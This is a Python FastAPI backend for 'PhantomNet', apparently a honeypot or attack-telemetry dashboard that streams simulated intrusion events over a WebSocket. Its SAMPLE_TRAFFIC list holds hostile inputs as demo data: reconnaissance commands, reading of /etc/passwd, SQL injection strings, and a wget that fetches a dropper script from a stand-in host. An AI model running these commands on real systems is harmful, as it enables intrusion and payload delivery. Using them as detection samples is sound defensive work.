import asyncio
import json
import random
import sys
from pathlib import Path

from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Request, HTTPException
from fastapi.responses import JSONResponse
from fastapi.staticfiles import StaticFiles

PROJECT_ROOT = Path(__file__).resolve().parent.parent
FRONTEND_ROOT = PROJECT_ROOT / "frontend"

if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from analysis.behavior import assess_behavior
from network.interceptor import intercept_event, capture_activity
from telemetry import service

app = FastAPI(title="PhantomNet")

SAMPLE_TRAFFIC = [
    ("192.168.1.105", "whoami && uname -a", "SES-101"),
    ("10.0.0.42", "SELECT * FROM users WHERE username='admin' OR 1=1;--", "SES-102"),
    ("172.16.0.19", "cat /etc/passwd", "SES-103"),
    ("192.168.1.88", "ls -la /var/www/html", "SES-104"),
    ("10.0.0.77", "UNION SELECT NULL, version(), user()--", "SES-105"),
    ("192.168.1.105", "wget http://lab-test.local/dropper.sh -O /tmp/run.sh", "SES-101"),
]


@app.get("/api/health")
def health():
    return service.health()


@app.get("/api/events")
def get_events(limit: int = 100):
    if not 1 <= limit <= 500:
        raise HTTPException(400, "Limit must be between 1 and 500")
    return {"events": service.get_events(limit=limit)}


@app.post("/api/demo/event")
async def demo_event(request: Request):
    try:
        length = int(request.headers.get("Content-Length", "0"))
        if length <= 0 or length > 4096:
            raise ValueError("Invalid request size")

        data = await request.json()

        if not isinstance(data, dict):
            raise ValueError("Request body must be a JSON object")

        event = capture_activity(
            activity=data.get("activity"),
            session_id=data.get("session_id"),
            action=data.get("action"),
        )

        return JSONResponse({"event": event}, status_code=201)

    except (ValueError, TypeError) as exc:
        raise HTTPException(400, str(exc))
    except json.JSONDecodeError:
        raise HTTPException(400, "Invalid JSON")


@app.websocket("/ws")
async def telemetry(websocket: WebSocket):
    await websocket.accept()
    idx = 0

    try:
        while True:
            ip, raw_payload, session_id = SAMPLE_TRAFFIC[
                idx % len(SAMPLE_TRAFFIC)
            ]
            idx += 1

            intercepted = intercept_event(ip, raw_payload, session_id)
            enriched = assess_behavior(intercepted)

            payload = {
                **enriched,
                "command": enriched["payload"],
                "sql_query": (
                    enriched["payload"]
                    if enriched["event_type"] == "sql_probe"
                    else "N/A"
                ),
            }

            await websocket.send_json(payload)
            await asyncio.sleep(random.uniform(1.5, 3.0))

    except WebSocketDisconnect:
        pass


app.mount("/", StaticFiles(directory=str(FRONTEND_ROOT), html=True), name="frontend")
